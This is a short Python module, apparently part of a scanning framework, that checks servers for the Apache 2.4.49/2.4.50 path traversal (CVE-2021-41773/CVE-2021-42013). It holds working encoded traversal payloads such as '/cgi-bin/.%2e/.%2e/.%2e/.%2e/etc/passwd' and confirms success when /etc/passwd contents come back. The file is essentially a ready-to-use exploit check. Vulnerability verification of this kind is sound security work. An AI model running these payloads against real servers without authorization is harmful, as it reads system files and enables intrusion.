"""CVE-2021-41773 / CVE-2021-42013 — Apache 2.4.49/2.4.50 path traversal.

Single GET with an encoded path traversal; confirms when /etc/passwd content
(root:x:...) comes back. Non-destructive read only. Applies to Apache.
"""
import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from base import AttackModule, Result

TRAVERSAL_PATHS = [
    "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd",
    "/.%2e/.%2e/.%2e/.%2e/etc/passwd",
]


class CveApacheTraversal(AttackModule):
    name = "cve_verify_apache_traversal"
    cve = "CVE-2021-41773"
    severity = "critical"
    applies_to = ("apache",)
    kind = "http"

    def check(self, target: str, session) -> Result:
        base = target.rstrip("/")
        for p in TRAVERSAL_PATHS:
            st, hdrs, body = session.get(base + p)
            if st == 200 and body and "root:x:" in body:
                return Result(module=self.name, target=target, confirmed=True,
                              severity=self.severity, cve=self.cve,
                              evidence=f"path traversal returned /etc/passwd via {p}")
        return Result(module=self.name, target=target, confirmed=False,
                      severity=self.severity, cve=self.cve,
                      evidence="traversal probe returned no /etc/passwd content")
